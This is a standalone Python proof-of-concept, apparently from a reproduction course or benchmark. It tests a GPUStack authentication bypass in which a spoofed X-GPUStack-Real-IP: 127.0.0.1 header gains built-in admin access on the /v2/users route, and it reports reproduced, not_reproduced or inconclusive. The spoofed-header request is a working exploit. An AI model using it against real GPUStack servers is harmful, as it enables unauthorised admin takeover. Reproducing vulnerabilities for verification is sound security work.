#!/usr/bin/env python3
"""GPUStack CVE-2026-102895 - unauthenticated authentication bypass to built-in admin.

Benign, loopback-only, stdlib-only PoC. In embedded gateway mode the server trusts the
client-controlled request header ``X-GPUStack-Real-IP`` as the caller's IP; a value of ``127.0.0.1``
makes ``get_current_user`` hand back the built-in admin while ``force_auth_localhost`` is false (the
default). This PoC sends ONE such spoofed-header request to the admin-only user-list route and checks
that the admin-only secret (the per-run flag, seeded into the admin's profile) comes back - i.e. it
actually obtained admin, not a memorised value.

Three-state contract: prints exactly one of reproduced / not_reproduced / inconclusive on the LAST
line, exit 0 / 1 / 2. Never prints the flag.

Authorized, course-only, loopback-only.
"""

import os
import sys
import urllib.error
import urllib.request

ADMIN_ROUTE = "/v2/users"  # admin-only (Depends(get_admin_user)); lists users incl. admin.full_name
SPOOF_HEADER = "X-GPUStack-Real-IP"


def _get(url: str):
    req = urllib.request.Request(
        url, method="GET", headers={SPOOF_HEADER: "127.0.0.1", "Accept": "application/json"}
    )
    with urllib.request.urlopen(req, timeout=15) as resp:  # noqa: S310
        return resp.status, resp.read().decode("utf-8", "replace")


def main() -> None:
    base = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080").rstrip("/")
    expected_flag = os.environ.get("ARES_RUN_FLAG", "")
    url = base + ADMIN_ROUTE

    print("[*] CVE-2026-102895: spoof X-GPUStack-Real-IP: 127.0.0.1 -> built-in admin")
    print(f"[*] target: {url}")

    try:
        status, body = _get(url)
    except urllib.error.HTTPError as exc:
        # 401/403 => the loopback-admin bypass is blocked, but the service answered (reachable).
        if exc.code in (401, 403):
            print(f"[-] admin route rejected the spoofed request (HTTP {exc.code}); bypass blocked")
            print("not_reproduced")
            sys.exit(1)
        print(f"[?] unexpected HTTP {exc.code} from admin route")
        print("inconclusive")
        sys.exit(2)
    except Exception as exc:  # noqa: BLE001  (connect error / timeout -> cannot tell)
        print(f"[?] request failed: {type(exc).__name__}")
        print("inconclusive")
        sys.exit(2)

    if status != 200:
        print(f"[-] admin route returned HTTP {status}; bypass not demonstrated")
        print("not_reproduced")
        sys.exit(1)

    if expected_flag and expected_flag.strip() in body:
        print("[+] admin-only secret returned via the spoofed-header request; bypass confirmed")
        print("reproduced")
        sys.exit(0)
    if expected_flag:
        print("[-] admin route answered 200 but the per-run secret was absent; not confirmed")
        print("not_reproduced")
        sys.exit(1)
    # No flag to compare (manual run): a 200 from the admin-only route is itself the bypass.
    print("[+] admin-only route answered 200 to an unauthenticated spoofed-header request")
    print("reproduced")
    sys.exit(0)


if __name__ == "__main__":
    main()
